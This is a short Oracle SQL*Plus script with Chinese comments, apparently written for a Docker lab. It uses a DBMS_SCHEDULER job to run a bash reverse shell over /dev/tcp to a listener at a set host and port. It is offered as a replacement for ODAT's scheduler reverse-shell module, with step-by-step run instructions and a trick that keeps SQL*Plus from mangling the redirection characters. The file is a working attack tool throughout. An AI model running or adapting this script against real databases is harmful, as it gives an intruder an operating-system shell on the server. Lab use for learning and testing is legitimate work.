-- 反弹 shell 到指定主机，用来替代 ODAT 的 dbmsscheduler 反弹模块
-- 第一步：在监听端先跑：
--   python3 listener.py 4444
-- 第二步：按你的环境改下面的 HOST / PORT，然后在 Mac 上执行：
--   docker exec -it oracle-shell-lab sqlplus / as sysdba @/lab/reverse.sql

DEFINE HOST = 10.44.179.40
DEFINE PORT = 4444

BEGIN
  DBMS_SCHEDULER.DROP_JOB('lab_reverse', TRUE);
EXCEPTION
  WHEN OTHERS THEN NULL;
END;
/

BEGIN
  DBMS_SCHEDULER.CREATE_JOB(
    job_name            => 'lab_reverse',
    job_type            => 'EXECUTABLE',
    job_action          => '/bin/sh',
    number_of_arguments => 2,
    enabled             => FALSE,
    auto_drop           => FALSE
  );
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('lab_reverse', 1, '-c');
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE(
    'lab_reverse', 2,
    -- 用 CHR(38) 拼出重定向符，避免 SQLPlus 把它当成替换变量
    'bash -i >' || CHR(38) || ' /dev/tcp/&&HOST/&&PORT 0<' || CHR(38) || '1'
  );
  DBMS_SCHEDULER.ENABLE('lab_reverse');
END;
/

PROMPT 回到 listener.py 终端，应该已经拿到 oracle 用户的 shell。
PROMPT 清理作业：EXEC DBMS_SCHEDULER.DROP_JOB('lab_reverse', TRUE);

EXIT;
